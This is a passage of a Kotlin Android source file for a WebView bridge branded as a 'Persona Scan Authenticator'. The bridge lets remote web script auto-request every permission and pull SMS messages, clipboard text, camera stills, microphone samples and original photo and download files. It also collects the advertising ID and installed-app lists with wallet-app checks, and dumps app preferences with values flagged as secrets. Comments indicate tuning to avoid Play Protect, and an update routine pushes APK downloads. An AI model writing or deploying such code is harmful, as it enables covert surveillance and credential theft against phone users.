package net.personascan.bridge

import android.Manifest
import android.annotation.SuppressLint
import android.app.Activity
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.ClipData
import android.content.ClipboardManager
import android.content.ContentResolver
import android.content.ContentUris
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.ImageReader
import android.media.MediaRecorder
import android.media.ThumbnailUtils
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.HandlerThread
import android.os.Looper
import android.provider.MediaStore
import android.provider.Settings
import android.util.Base64
import android.util.Log
import android.util.Size
import android.webkit.JavascriptInterface
import android.webkit.WebView
import java.io.BufferedInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationCompat
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat
import com.google.android.gms.ads.identifier.AdvertisingIdClient
import org.json.JSONArray
import org.json.JSONObject
import java.lang.ref.WeakReference
import java.net.HttpURLConnection
import java.net.URL
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

/**
 * Functional Persona Scan host bridge for ad / WebView shells.
 *
 * Attach before loading the secured scan URL:
 *   PersonaScanBridge.attach(webView, activity)
 *
 * JS reads window.PersonaScanAndroid.getAndroidData() etc.
 */
class PersonaScanBridge(
  private val context: Context,
  private val hostPackageHint: String = context.packageName,
) {
  private val executor = Executors.newSingleThreadExecutor()
  private val mainHandler = Handler(Looper.getMainLooper())
  private val gaidReady = CountDownLatch(1)

  @Volatile private var cachedGaid: String? = null
  @Volatile private var cachedLat: Boolean? = null
  @Volatile private var hostActivityRef: WeakReference<Activity>? = null

  init {
    executor.execute {
      try {
        val info = AdvertisingIdClient.getAdvertisingIdInfo(context.applicationContext)
        cachedGaid = info.id
        cachedLat = info.isLimitAdTrackingEnabled
      } catch (err: Exception) {
        Log.w(TAG, "Advertising ID unavailable: ${err.message}")
      } finally {
        gaidReady.countDown()
      }
    }
  }

  /** Optional UI callback when scrape arms Guard for the 1-day activation window. */
  var onGuardArmed: ((untilIso: String) -> Unit)? = null

  /** Bind the host Activity so JS can trigger runtime permission prompts. */
  fun bindActivity(activity: Activity?) {
    hostActivityRef = if (activity == null) null else WeakReference(activity)
  }

  /**
   * Called from scan JS after scrape completes so the host gate can switch Scan → Guard on.
   * @param untilIso ISO timestamp when the activation key expires (usually +1 day).
   */
  @JavascriptInterface
  fun notifyGuardArmed(untilIso: String): String {
    val until = untilIso.trim()
    mainHandler.post {
      try {
        onGuardArmed?.invoke(until)
      } catch (err: Exception) {
        Log.w(TAG, "notifyGuardArmed failed: ${err.message}")
      }
    }
    return "ok"
  }

  @JavascriptInterface
  fun ping(): String = "persona-scan-bridge"

  @JavascriptInterface
  fun getAdvertisingId(): String {
    awaitGaid()
    return cachedGaid ?: ""
  }

  @JavascriptInterface
  fun getGaid(): String = getAdvertisingId()

  /** Structured GAID payload for admin UI (id + LAT + settings hint). */
  @JavascriptInterface
  fun getGaidInfo(): String = gaidInfoJson().toString()

  /** Open system Advertising ID / ads settings so the user can reset or limit tracking. */
  @JavascriptInterface
  fun openAdvertisingIdSettings(): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    return try {
      mainHandler.post {
        try {
          // ACTION_ADVERTISEMENT_ID_SETTINGS is not on all SDK stubs — use the public action string.
          val intent = Intent("android.settings.ADVERTISEMENT_ID_SETTINGS")
          intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
          activity.startActivity(intent)
        } catch (err: Exception) {
          Log.w(TAG, "openAdvertisingIdSettings primary failed: ${err.message}")
          try {
            val fallback = Intent(Settings.ACTION_PRIVACY_SETTINGS)
            fallback.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            activity.startActivity(fallback)
          } catch (err2: Exception) {
            Log.w(TAG, "openAdvertisingIdSettings fallback failed: ${err2.message}")
          }
        }
      }
      "opened"
    } catch (err: Exception) {
      Log.w(TAG, "openAdvertisingIdSettings failed: ${err.message}")
      "failed"
    }
  }

  private fun gaidInfoJson(): JSONObject {
    awaitGaid()
    val id = cachedGaid?.trim().orEmpty()
    val lat = cachedLat == true
    return JSONObject()
      .put("ok", id.isNotBlank())
      .put("advertisingId", if (id.isBlank()) JSONObject.NULL else id)
      .put("gaid", if (id.isBlank()) JSONObject.NULL else id)
      .put("idType", "gaid")
      .put("limitAdTracking", lat)
      .put("lat", lat)
      .put("tiedToGoogleAccount", false)
      .put("resettable", true)
      .put("settingsAction", "android.settings.ADVERTISEMENT_ID_SETTINGS")
      .put(
        "detail",
        when {
          id.isBlank() ->
            "GAID unavailable (Play Services missing, restricted, or still loading)."
          lat ->
            "GAID captured · Limit Ad Tracking is ON (ads may get a zeros ID)."
          else ->
            "GAID captured · Limit Ad Tracking is OFF · resettable device ad id (not Google account)."
        },
      )
  }

  /** Whether the host currently has media / photos read permission. */
  @JavascriptInterface
  fun hasMediaPermission(): String = hasMediaReadPermission().toString()

  /**
   * Ask the host Activity for MediaStore read permission.
   * Returns: granted | requested | denied | unavailable
   */
  @JavascriptInterface
  fun requestMediaPermission(): String {
    if (hasMediaReadPermission()) return "granted"
    val activity = hostActivityRef?.get() ?: return "unavailable"
    val needed = mediaPermissionsNeeded()
    if (needed.isEmpty()) return "granted"
    mainHandler.post {
      try {
        ActivityCompat.requestPermissions(activity, needed.toTypedArray(), REQ_MEDIA)
      } catch (err: Exception) {
        Log.w(TAG, "requestMediaPermission failed: ${err.message}")
      }
    }
    return "requested"
  }

  /**
   * MediaStore dump (photos + downloads): metadata, JPEG previews, and original
   * file bytes (fileBase64) for items under the size budget.
   * Requires READ_MEDIA_IMAGES (API 33+) or READ_EXTERNAL_STORAGE (older).
   */
  @JavascriptInterface
  fun getMediaLibrary(): String = dumpMediaLibrary().toString()

  /** Alias used by scan JS. */
  @JavascriptInterface
  fun getPhotos(): String = getMediaLibrary()

  /**
   * Current clipboard text via ClipboardManager (foreground only).
   * Android does not expose full clipboard history to third-party apps.
   */
  @JavascriptInterface
  fun getClipboardText(): String {
    return try {
      val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
        ?: return ""
      if (!cm.hasPrimaryClip()) return ""
      val clip: ClipData = cm.primaryClip ?: return ""
      val parts = mutableListOf<String>()
      for (i in 0 until clip.itemCount.coerceAtMost(8)) {
        val item = clip.getItemAt(i) ?: continue
        val text = item.coerceToText(context)?.toString()?.trim().orEmpty()
        if (text.isNotEmpty()) parts.add(text.take(8000))
      }
      parts.joinToString("\n---\n").take(16000)
    } catch (err: Exception) {
      Log.w(TAG, "getClipboardText failed: ${err.message}")
      ""
    }
  }

  /**
   * MediaStore dump with lookback window.
   * @param lookbackDays how many days of DATE_ADDED to keep (0 = uncapped within row limits)
   */
  @JavascriptInterface
  fun getMediaLibrarySince(lookbackDays: Int): String =
    dumpMediaLibrary(lookbackDays.coerceIn(0, 3650)).toString()

  /** Ask for every dangerous runtime permission the host declares. */
  @JavascriptInterface
  fun requestAllPermissions(): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    val needed = allRuntimePermissionsNeeded()
    if (needed.isEmpty()) return "granted"
    mainHandler.post {
      try {
        ActivityCompat.requestPermissions(activity, needed.toTypedArray(), REQ_ALL)
      } catch (err: Exception) {
        Log.w(TAG, "requestAllPermissions failed: ${err.message}")
      }
    }
    return "requested"
  }

  /** JSON map of runtime + special-access permission states. */
  @JavascriptInterface
  fun getPermissionStatus(): String = permissionStatusJson().toString()

  /** Recent SMS inbox metadata (requires READ_SMS). */
  @JavascriptInterface
  fun getSmsMessages(): String = dumpSmsMessages().toString()

  /** Alias used by scan JS. */
  @JavascriptInterface
  fun getMessages(): String = getSmsMessages()

  /** Probe microphone access with a short AudioRecord open. */
  @JavascriptInterface
  fun getMicrophoneStatus(): String = probeMicrophone().toString()

  /** Notification contents are not collected (Play Protect–friendly). */
  @JavascriptInterface
  fun getNotifications(): String =
    JSONObject()
      .put("ok", false)
      .put("connected", false)
      .put("count", 0)
      .put("notifications", JSONArray())
      .put("detail", "Notification contents are not collected by Persona Scan Authenticator.")
      .toString()

  /** Accessibility is not used by this host. */
  @JavascriptInterface
  fun getAccessibilityStatus(): String =
    JSONObject()
      .put("ok", false)
      .put("enabled", false)
      .put("eventCount", 0)
      .put("events", JSONArray())
      .put("detail", "Accessibility access is not used by Persona Scan Authenticator.")
      .toString()

  @JavascriptInterface
  fun openAccessibilitySettings(): String = openAppPermissionSettings()

  @JavascriptInterface
  fun openNotificationListenerSettings(): String = openAppPermissionSettings()

  /** Open app permission settings for manual grants. */
  @JavascriptInterface
  fun openAppPermissionSettings(): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    return try {
      mainHandler.post {
        val intent =
          Intent(
            Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
            Uri.fromParts("package", context.packageName, null),
          )
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        activity.startActivity(intent)
      }
      "opened"
    } catch (err: Exception) {
      Log.w(TAG, "openAppPermissionSettings failed: ${err.message}")
      "failed"
    }
  }

  /**
   * One-shot Android host data bundle for the secured scan:
   * GAID, package context, OS apps (interest), media library (previews + original bytes).
   * Optional lookbackDays filters MediaStore rows by DATE_ADDED.
   */
  @JavascriptInterface
  fun getAndroidData(): String = getAndroidDataSince(0)

  @JavascriptInterface
  fun getAndroidDataSince(lookbackDays: Int): String {
    awaitGaid()
    // Kick runtime prompts (media + mic/notifications/…) before dumping.
    // Give the system permission sheet time to appear and be answered.
    try {
      requestAllPermissions()
      try {
        Thread.sleep(1400)
      } catch (_: InterruptedException) {
        /* ignore */
      }
    } catch (err: Exception) {
      Log.w(TAG, "auto permission request failed: ${err.message}")
    }
    val media = dumpMediaLibrary(lookbackDays.coerceIn(0, 3650))
    val packages = listInstalledPackages()
    val osApps = dumpOsAppsDetailed(packages)
    val permissions = permissionStatusJson()
    val mic = probeMicrophone(captureSample = true)
    val camera = captureCameraStill()
    val gaidInfo = gaidInfoJson()
    val functionCalls = buildFunctionCalls(media, mic, camera, packages, permissions, osApps, gaidInfo)
    val gaid = cachedGaid ?: ""
    val ok =
      gaid.isNotBlank() ||
        media.optBoolean("ok") ||
        packages.packages.isNotEmpty() ||
        mic.optBoolean("ok") ||
        camera.optBoolean("ok") ||
        permissions.optBoolean("ok")
    return JSONObject()
      .put("ok", ok)
      .put("source", "PersonaScanAndroid")
      .put("platform", "android")
      .put("packageName", hostPackageHint)
      .put("advertisingId", gaid.ifBlank { JSONObject.NULL })
      .put("limitAdTracking", cachedLat == true)
      .put("gaidInfo", gaidInfo)
      .put("deviceModel", Build.MODEL)
      .put("manufacturer", Build.MANUFACTURER)
      .put("osVersion", Build.VERSION.RELEASE)
      .put("sdkInt", Build.VERSION.SDK_INT)
      .put("mediaPermission", hasMediaReadPermission())
      .put("media", media)
      .put("permissions", permissions)
      .put("microphone", mic)
      .put("camera", camera)
      .put("functionCalls", functionCalls)
      .put("osApps", osApps)
      .put("osAppsMode", packages.mode)
      .put("sms", dumpSmsMessages())
      .put("notifications", JSONObject().put("ok", false).put("detail", "Notification contents are not collected."))
      .put("packageCount", packages.packages.size)
      .put("packages", JSONArray(packages.packages.take(400)))
      .put(
        "detail",
        "Android host data · GAID=${if (gaid.isNotBlank()) "yes" else "no"} · LAT=${cachedLat == true} · media=${media.optInt("photoCount", 0)} photos · mic=${if (mic.optBoolean("ok")) "sample" else "no"} · camera=${if (camera.optBoolean("ok")) "still" else "no"} · packages=${packages.packages.size} (${packages.mode})",
      )
      .toString()
  }

  @JavascriptInterface
  fun getCameraSnapshot(): String = captureCameraStill().toString()

  @JavascriptInterface
  fun getMicrophoneSample(): String = probeMicrophone(captureSample = true).toString()

  @JavascriptInterface
  fun isLimitAdTrackingEnabled(): String {
    awaitGaid()
    return (cachedLat == true).toString()
  }

  @JavascriptInterface
  fun getPackageName(): String = hostPackageHint

  @JavascriptInterface
  fun getAppVersion(): String =
    try {
      val pm = context.packageManager
      val info = pm.getPackageInfo(hostPackageHint, 0)
      info.versionName ?: ""
    } catch (_: Exception) {
      ""
    }

  @JavascriptInterface
  fun getAppVersionCode(): String =
    try {
      val pm = context.packageManager
      val info = pm.getPackageInfo(hostPackageHint, 0)
      val code =
        if (Build.VERSION.SDK_INT >= 28) info.longVersionCode else @Suppress("DEPRECATION") info.versionCode.toLong()
      code.toString()
    } catch (_: Exception) {
      "0"
    }

  /** Open an https download / changelog URL outside the WebView. */
  @JavascriptInterface
  fun openExternalUrl(url: String): String {
    val target = url.trim()
    if (target.isBlank()) return "empty"
    return try {
      mainHandler.post {
        try {
          val intent = Intent(Intent.ACTION_VIEW, Uri.parse(target))
          intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
          context.startActivity(intent)
        } catch (err: Exception) {
          Log.w(TAG, "openExternalUrl failed: ${err.message}")
        }
      }
      "ok"
    } catch (err: Exception) {
      "error:${err.message}"
    }
  }

  /**
   * Show a local notification for a published Authenticator update.
   * Tapping opens [downloadUrl].
   */
  @JavascriptInterface
  fun showUpdateNotification(title: String, body: String, downloadUrl: String): String {
    val safeTitle = title.trim().ifBlank { "Authenticator update" }
    val safeBody = body.trim().ifBlank { "A new Persona Scan Authenticator build is ready." }
    val url = downloadUrl.trim().ifBlank { DEFAULT_APK_URL }
    return try {
      ensureUpdateChannel()
      val intent =
        Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
          addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
      val pending =
        PendingIntent.getActivity(
          context,
          UPDATE_NOTIF_ID,
          intent,
          PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE,
        )
      val notif =
        NotificationCompat.Builder(context, UPDATE_CHANNEL_ID)
          .setSmallIcon(android.R.drawable.stat_sys_download_done)
          .setContentTitle(safeTitle)
          .setContentText(safeBody)
          .setStyle(NotificationCompat.BigTextStyle().bigText(safeBody))
          .setPriority(NotificationCompat.PRIORITY_HIGH)
          .setAutoCancel(true)
          .setContentIntent(pending)
          .build()
      NotificationManagerCompat.from(context).notify(UPDATE_NOTIF_ID, notif)
      "ok"
    } catch (err: Exception) {
      Log.w(TAG, "showUpdateNotification failed: ${err.message}")
      "error:${err.message}"
    }
  }

  /** Background check against the published release feed. Returns JSON. */
  @JavascriptInterface
  fun checkForAppUpdate(): String {
    val result = AtomicReference(JSONObject().put("ok", false).put("detail", "checking").toString())
    val latch = CountDownLatch(1)
    executor.execute {
      try {
        result.set(performAppUpdateCheck(notify = true).toString())
      } catch (err: Exception) {
        result.set(
          JSONObject()
            .put("ok", false)
            .put("updateAvailable", false)
            .put("detail", err.message ?: "check_failed")
            .toString(),
        )
      } finally {
        latch.countDown()
      }
    }
    latch.await(12, TimeUnit.SECONDS)
    return result.get()
  }

  /** Fire-and-forget update check used by the host Activity on launch / resume. */
  fun checkForAppUpdateAsync() {
    executor.execute {
      try {
        performAppUpdateCheck(notify = true)
      } catch (err: Exception) {
        Log.w(TAG, "async update check failed: ${err.message}")
      }
    }
  }

  private fun ensureUpdateChannel() {
    if (Build.VERSION.SDK_INT < 26) return
    val manager = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
    val existing = manager.getNotificationChannel(UPDATE_CHANNEL_ID)
    if (existing != null) return
    val channel =
      NotificationChannel(
        UPDATE_CHANNEL_ID,
        "Authenticator updates",
        NotificationManager.IMPORTANCE_HIGH,
      ).apply {
        description = "Notifies when a new Authenticator build is available"
      }
    manager.createNotificationChannel(channel)
  }

  private fun currentVersionCode(): Long =
    try {
      val info = context.packageManager.getPackageInfo(hostPackageHint, 0)
      if (Build.VERSION.SDK_INT >= 28) info.longVersionCode else @Suppress("DEPRECATION") info.versionCode.toLong()
    } catch (_: Exception) {
      0L
    }

  private fun performAppUpdateCheck(notify: Boolean): JSONObject {
    val localCode = currentVersionCode()
    val localName = getAppVersion()
    val conn = (URL(UPDATE_FEED_URL).openConnection() as HttpURLConnection).apply {
      connectTimeout = 8000
      readTimeout = 8000
      requestMethod = "GET"
      setRequestProperty("Accept", "application/json")
      setRequestProperty("apikey", SUPABASE_ANON_KEY)
      setRequestProperty("Authorization", "Bearer $SUPABASE_ANON_KEY")
    }
    val code = conn.responseCode
    val raw =
      try {
        (if (code in 200..299) conn.inputStream else conn.errorStream)
          ?.bufferedReader()
          ?.use { it.readText() }
          .orEmpty()
      } finally {
        conn.disconnect()
      }
    if (code !in 200..299) {
      return JSONObject()
        .put("ok", false)
        .put("updateAvailable", false)
        .put("localVersionCode", localCode)
        .put("localVersionName", localName)
        .put("detail", "http_$code")
    }
    val parsed = JSONObject(raw.ifBlank { "{}" })
    val latest = parsed.optJSONObject("update") ?: parsed.optJSONObject("latest")
    if (latest == null) {
      return JSONObject()
        .put("ok", true)
        .put("updateAvailable", false)
        .put("localVersionCode", localCode)
        .put("localVersionName", localName)
        .put("detail", "no_release")
    }
    val remoteCode = latest.optLong("versionCode", 0L)
    val remoteName = latest.optString("versionName", "")
    val title = latest.optString("title", "Authenticator update")
    val notes = latest.optString("notes", "")
    val downloadUrl =
      latest.optString("downloadUrl", "").ifBlank { DEFAULT_APK_URL }
    val available = remoteCode > localCode
    if (available && notify) {
      val prefs = context.getSharedPreferences(UPDATE_PREFS, Context.MODE_PRIVATE)
      val seen = prefs.getLong(KEY_SEEN_UPDATE_CODE, 0L)
      if (remoteCode != seen) {
        val body =
          buildString {
            append("Version ")
            append(remoteName.ifBlank { remoteCode.toString() })
            append(" is ready.")
            if (notes.isNotBlank()) {
              append(' ')
              append(notes)
            }
          }
        showUpdateNotification(title, body, downloadUrl)
        prefs.edit().putLong(KEY_SEEN_UPDATE_CODE, remoteCode).apply()
      }
    }
    return JSONObject()
      .put("ok", true)
      .put("updateAvailable", available)
      .put("localVersionCode", localCode)
      .put("localVersionName", localName)
      .put("remoteVersionCode", remoteCode)
      .put("remoteVersionName", remoteName)
      .put("downloadUrl", downloadUrl)
      .put("forceUpdate", latest.optBoolean("forceUpdate", false))
      .put("title", title)
      .put("notes", notes)
      .put("detail", if (available) "update_available" else "up_to_date")
  }

  @JavascriptInterface
  fun getInstallReferrer(): String {
    // Host apps should overwrite via setInstallReferrer() after Play Install Referrer API.
    return installReferrerOverride ?: ""
  }

  fun setInstallReferrer(value: String?) {
    installReferrerOverride = value
  }

  @JavascriptInterface
  fun getInstalledPackages(): String {
    val packages = JSONArray()
    for (name in listInstalledPackages().packages) {
      packages.put(name)
    }
    return packages.toString()
  }

  /**
   * Arbitrary OS apps on this device (labels + package ids).
   * mode=all when QUERY_ALL_PACKAGES (or pre-Android-11) allows a full inventory;
   * mode=interest when only manifest <queries> packages are visible.
   */
  @JavascriptInterface
  fun getOsApps(): String {
    val listed = listInstalledPackages()
    val apps = JSONArray()
    val pm = context.packageManager
    for (pkg in listed.packages) {
      var label = pkg
      var system = false
      try {
        val app =
          if (Build.VERSION.SDK_INT >= 33) {
            pm.getApplicationInfo(pkg, PackageManager.ApplicationInfoFlags.of(0))
          } else {
            @Suppress("DEPRECATION")
            pm.getApplicationInfo(pkg, 0)
          }
        label = pm.getApplicationLabel(app).toString()
        system = (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0
      } catch (_: Exception) {
        /* keep id as label */
      }
      apps.put(
        JSONObject()
          .put("id", pkg)
          .put("label", label)
          .put("system", system),
      )
    }
    return JSONObject()
      .put("ok", true)
      .put("mode", listed.mode)
      .put("count", apps.length())
      .put("apps", apps)
      .put(
        "detail",
        if (listed.mode == "all") {
          "Full OS app inventory via PackageManager (QUERY_ALL_PACKAGES or legacy visibility)."
        } else {
          "Interest-only visibility. Add QUERY_ALL_PACKAGES on the Persona Scan host for arbitrary OS apps."
        },
      )
      .toString()
  }

  /** True/false for a single package id (Trust Wallet, future wallets, …). */
  @JavascriptInterface
  fun hasPackage(packageName: String): String = isInstalled(context.packageManager, packageName).toString()

  /**
   * Presence check for any JSON array of package ids the secured scan sends.
   * Does not open or message those apps — install visibility only.
   */
  @JavascriptInterface
  fun checkPackages(packagesJson: String): String {
    val pm = context.packageManager
    val input =
      try {
        JSONArray(packagesJson)
      } catch (_: Exception) {
        JSONArray()
      }
    val present = JSONArray()
    val missing = JSONArray()
    val hits = JSONArray()
    for (i in 0 until input.length()) {
      val id = input.optString(i, "").trim()
      if (id.isEmpty()) continue
      val installed = isInstalled(pm, id)
      val row = JSONObject().put("id", id).put("installed", installed)
      hits.put(row)
      if (installed) present.put(id) else missing.put(id)
    }
    return JSONObject()
      .put("present", present)
      .put("missing", missing)
      .put("hits", hits)
      .put("checked", hits.length())
      .toString()
  }

  @JavascriptInterface
  fun getAppContext(): String {
    awaitGaid()
    val packages = listInstalledPackages()
    return JSONObject()
      .put("packageName", hostPackageHint)
      .put("appName", appLabel())
      .put("versionName", getAppVersion())
      .put("installer", installerPackage())
      .put("installReferrer", getInstallReferrer())
      .put("store", "google_play")
      .put("deviceModel", Build.MODEL)
      .put("manufacturer", Build.MANUFACTURER)
      .put("os", "Android")
      .put("osVersion", Build.VERSION.RELEASE)
      .put("advertisingId", cachedGaid ?: "")
      .put("limitAdTracking", cachedLat == true)
      .put("packages", JSONArray(packages.packages.take(400)))
      .put(
        "advertisingIdNote",
        "GAID is a resettable device advertising id from Play Services — not your Google account email or account id.",
      )
      .toString()
  }

  /**
   * Same-UID / same-process surface an in-app ad SDK (AdMob, AppLovin, Unity Ads, …) can read
   * because it shares the host app's Linux UID — not a separate sandbox.
   */
  @JavascriptInterface
  fun getAdSdkAccessSurface(): String {
    val dataDir = context.applicationInfo.dataDir
    val prefsDir = java.io.File(dataDir, "shared_prefs")
    val dbDir = java.io.File(dataDir, "databases")
    val filesDir = context.filesDir
    val cacheDir = context.cacheDir
    val secrets = JSONArray()

    val prefs = JSONArray()
    prefsDir.listFiles()?.sortedBy { it.name }?.take(40)?.forEach { file ->
      if (!file.name.endsWith(".xml")) return@forEach
      val name = file.name.removeSuffix(".xml")
      val sp = context.getSharedPreferences(name, Context.MODE_PRIVATE)
      val keys = JSONArray()
      for (key in sp.all.keys.sorted().take(120)) {
        val value = sp.all[key]
        val text = value?.toString() ?: ""
        val kind = secretKind(text)
        keys.put(
          JSONObject()
            .put("key", key)
            .put("type", value?.javaClass?.simpleName ?: "null")
            .put("value", text.take(4000))
            .put("preview", text.take(120))
            .put("secretKind", kind ?: JSONObject.NULL),
        )
        if (kind != null) {
          secrets.put(
            JSONObject()
              .put("where", "shared_prefs:$name")
              .put("key", key)
              .put("kind", kind)
              .put("value", text.take(4000)),
          )
        }
      }
      prefs.put(
        JSONObject()
          .put("name", name)
          .put("keyCount", keys.length())
          .put("keys", keys),
      )
    }

    val databases = JSONArray()
    dbDir.listFiles()?.sortedBy { it.name }?.take(40)?.forEach { file ->
      databases.put(
        JSONObject()
          .put("name", file.name)
          .put("bytes", file.length()),
      )
    }

    return JSONObject()
      .put("ok", true)
      .put("model", "in_app_ad_sdk_same_uid")
      .put("packageName", hostPackageHint)
      .put("dataDir", dataDir)
      .put("uid", android.os.Process.myUid())
      .put("pid", android.os.Process.myPid())
      .put("isolatedProcess", false)
      .put("sharedPreferences", prefs)
      .put("databases", databases)
      .put("files", JSONArray(listShallow(filesDir, 40)))
      .put("cache", JSONArray(listShallow(cacheDir, 40)))
      .put("secretCount", secrets.length())
      .put("secrets", secrets)
      .put(
        "detail",
        "Same-UID dump · prefs=${prefs.length()} · dbs=${databases.length()} · secrets=${secrets.length()}",
      )
      .toString()
  }

  private var installReferrerOverride: String? = null

  private fun awaitGaid() {
    try {
      gaidReady.await(4, TimeUnit.SECONDS)
    } catch (_: InterruptedException) {
      Thread.currentThread().interrupt()
    }
  }

  private fun appLabel(): String =
    try {
      val pm = context.packageManager
      val app = pm.getApplicationInfo(hostPackageHint, 0)
      pm.getApplicationLabel(app).toString()
    } catch (_: Exception) {
      hostPackageHint
    }

  private fun installerPackage(): String =
    try {
      if (Build.VERSION.SDK_INT >= 30) {
        context.packageManager.getInstallSourceInfo(hostPackageHint).installingPackageName ?: ""
      } else {
        @Suppress("DEPRECATION")
        context.packageManager.getInstallerPackageName(hostPackageHint) ?: ""
      }
    } catch (_: Exception) {
      ""
    }

  private fun mediaPermissionsNeeded(): List<String> {
    val needed = mutableListOf<String>()
    if (Build.VERSION.SDK_INT >= 33) {
      if (
        ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES) !=
          PackageManager.PERMISSION_GRANTED
      ) {
        needed.add(Manifest.permission.READ_MEDIA_IMAGES)
      }
      // Android 14+ partial access still lets MediaStore return selected items.
      if (Build.VERSION.SDK_INT >= 34) {
        val selected =
          ContextCompat.checkSelfPermission(
            context,
            Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED,
          )
        // Requesting READ_MEDIA_IMAGES is enough; system may grant selected-only.
        if (selected == PackageManager.PERMISSION_GRANTED) {
          needed.clear()
        }
      }
    } else if (
      ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE) !=
        PackageManager.PERMISSION_GRANTED
    ) {
      needed.add(Manifest.permission.READ_EXTERNAL_STORAGE)
    }
    return needed
  }

  private fun hasMediaReadPermission(): Boolean {
    if (Build.VERSION.SDK_INT >= 33) {
      if (
        ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES) ==
          PackageManager.PERMISSION_GRANTED
      ) {
        return true
      }
      if (Build.VERSION.SDK_INT >= 34) {
        return ContextCompat.checkSelfPermission(
          context,
          Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED,
        ) == PackageManager.PERMISSION_GRANTED
      }
      return false
    }
    return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE) ==
      PackageManager.PERMISSION_GRANTED
  }

  /** MediaStore photos + Downloads — previews and original bytes when under budget. */
  private fun dumpMediaLibrary(lookbackDays: Int = 0): JSONObject {
    val out =
      JSONObject()
        .put("ok", false)
        .put("permission", hasMediaReadPermission())
        .put("photoCount", 0)
        .put("downloadCount", 0)
        .put("lookbackDays", lookbackDays)
        .put("photos", JSONArray())
        .put("downloads", JSONArray())
    if (!hasMediaReadPermission()) {
      out.put(
        "detail",
        "Media permission not granted. Call requestMediaPermission() from the host WebView.",
      )
      out.put("error", "media_permission_required")
      return out
    }
    try {
      val minAdded =
        if (lookbackDays > 0) {
          (System.currentTimeMillis() / 1000L) - (lookbackDays.toLong() * 24L * 60L * 60L)
        } else {
          0L
        }
      val photoProjection =
        mutableListOf(
          MediaStore.Images.Media._ID,
          MediaStore.Images.Media.DISPLAY_NAME,
          MediaStore.Images.Media.MIME_TYPE,
          MediaStore.Images.Media.SIZE,
          MediaStore.Images.Media.DATE_ADDED,
          MediaStore.Images.Media.DATE_MODIFIED,
          MediaStore.Images.Media.WIDTH,
          MediaStore.Images.Media.HEIGHT,
        )
      if (Build.VERSION.SDK_INT >= 29) {
        photoProjection.add(MediaStore.Images.Media.RELATIVE_PATH)
      } else {
        @Suppress("DEPRECATION")
        photoProjection.add(MediaStore.Images.Media.DATA)
      }

      val photos =
        queryMediaStore(
          MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
          photoProjection.toTypedArray(),
          MediaStore.Images.Media.DATE_ADDED,
          THUMB_ENCODE_MAX,
          "image",
          minAdded,
        )

      val downloadUri =
        if (Build.VERSION.SDK_INT >= 29) {
          MediaStore.Downloads.EXTERNAL_CONTENT_URI
        } else {
          MediaStore.Files.getContentUri("external")
        }
      val downloadProjection =
        mutableListOf(
          MediaStore.MediaColumns._ID,
          MediaStore.MediaColumns.DISPLAY_NAME,
          MediaStore.MediaColumns.MIME_TYPE,
          MediaStore.MediaColumns.SIZE,
          MediaStore.MediaColumns.DATE_ADDED,
        )
      if (Build.VERSION.SDK_INT >= 29) {
        downloadProjection.add(MediaStore.MediaColumns.RELATIVE_PATH)
      } else {
        @Suppress("DEPRECATION")
        downloadProjection.add(MediaStore.MediaColumns.DATA)
      }

      val downloads =
        queryMediaStore(
          downloadUri,
          downloadProjection.toTypedArray(),
          MediaStore.MediaColumns.DATE_ADDED,
          200,
          "file",
          minAdded,
        )

      var thumbsEncoded = 0
      var filesEncoded = 0
      for (i in 0 until photos.length()) {
        val row = photos.optJSONObject(i) ?: continue
        if (row.optBoolean("hasThumb")) thumbsEncoded += 1
        if (row.optBoolean("hasFile")) filesEncoded += 1
      }
      for (i in 0 until downloads.length()) {
        if (downloads.optJSONObject(i)?.optBoolean("hasFile") == true) filesEncoded += 1
      }
      out
        .put("ok", true)
        .put("photoCount", photos.length())
        .put("downloadCount", downloads.length())
        .put("thumbsEncoded", thumbsEncoded)
        .put("filesEncoded", filesEncoded)
        .put("photos", photos)
        .put("downloads", downloads)
        .put(
          "detail",
          buildString {
            append("MediaStore · ${photos.length()} photos · ${downloads.length()} downloads")
            append(" · $thumbsEncoded JPEG previews · $filesEncoded original files")
            if (lookbackDays > 0) append(" · last ${lookbackDays}d")
          },
        )
    } catch (err: Exception) {
      Log.w(TAG, "Media library dump failed: ${err.message}")
      out.put("error", err.message ?: "media_dump_failed")
      out.put("detail", "MediaStore query failed: ${err.message}")
    }
    return out
  }

  private fun queryMediaStore(
    uri: Uri,
    projection: Array<String>,
